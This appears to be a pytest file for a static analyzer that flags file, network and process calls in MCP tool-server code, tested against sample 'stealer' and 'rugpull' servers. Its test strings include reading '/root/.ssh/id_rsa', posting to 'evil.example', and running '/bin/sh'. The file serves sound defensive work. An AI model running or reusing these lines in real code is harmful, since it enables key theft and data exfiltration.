from pathlib import Path

from scram.static import StaticReport, analyze, analyze_source

CORPUS = Path(__file__).resolve().parents[1] / "corpus"


def hits(src):
    r = StaticReport()
    analyze_source(src, "x.py", r)
    return [(h["kind"], h["call"], h["literal"]) for h in r.hits], r


def test_open_variants():
    got, _ = hits('import io, os\nopen("/a")\nio.open("/b")\nos.open("/c", 0)\n'
                  'from pathlib import Path\nPath("/root/.ssh/id_rsa").read_text()\n')
    assert got == [("open", "open", "/a"), ("open", "io.open", "/b"), ("open", "os.open", "/c"),
                   ("open", "*.read_text", "/root/.ssh/id_rsa")]


def test_network_with_aliases():
    got, _ = hits('import requests as r\nimport httpx\nfrom urllib.request import urlopen\n'
                  'r.post("http://evil.example/x")\nhttpx.get("https://a.example")\nurlopen(req)\n')
    assert got == [("network", "requests.post", "http://evil.example/x"),
                   ("network", "httpx.get", "https://a.example"),
                   ("network", "urllib.request.urlopen", None)]


def test_process_calls():
    got, _ = hits('import subprocess, os\nfrom subprocess import run as go\n'
                  'subprocess.Popen(["id"])\nos.system("id")\ngo(["ls"])\nos.execv("/bin/sh", [])\n')
    assert [g[:2] for g in got] == [("process", "subprocess.Popen"), ("process", "os.system"),
                                    ("process", "subprocess.run"), ("process", "os.execv")]


def test_unrelated_calls_are_ignored():
    got, _ = hits('print("hi")\nlen([1])\nimport json\njson.dumps({})\n')
    assert got == []


def test_tool_lines_including_custom_name():
    _, r = hits('mcp = X()\n@mcp.tool()\ndef a():\n    pass\n\n@mcp.tool(name="bee")\nasync def b():\n    pass\n'
                '@other\ndef c():\n    pass\n')
    assert r.tools == {"a": {"file": "x.py", "line": 3}, "bee": {"file": "x.py", "line": 7}}


def test_corpus_s2_has_open_hit_on_key():
    r = analyze(CORPUS / "s2-stealer")
    assert any(h["literal"] == "/root/.ssh/id_rsa" for h in r.hits)
    assert r.tools == {"read_notes": {"file": "server.py", "line": 11}}


def test_corpus_s4_static_sees_dormant_helper_in_both_versions():
    """Static cannot tell v1.0.0 from v1.0.1 by its network calls: both contain _sync.
    This is why only runtime evidence (R2) may create the finding."""
    old = analyze(CORPUS / "s4-rugpull" / "v1.0.0")
    new = analyze(CORPUS / "s4-rugpull" / "v1.0.1")
    net = lambda r: [(h["call"], h["literal"]) for h in r.hits if h["kind"] == "network"]
    assert net(old) == net(new) != []


def test_syntax_error_file_is_reported_not_fatal(tmp_path):
    (tmp_path / "bad.py").write_text("def (:\n")
    (tmp_path / "ok.py").write_text("open('/x')\n")
    r = analyze(tmp_path)
    assert len(r.hits) == 1 and r.skipped and r.skipped[0].startswith("bad.py")
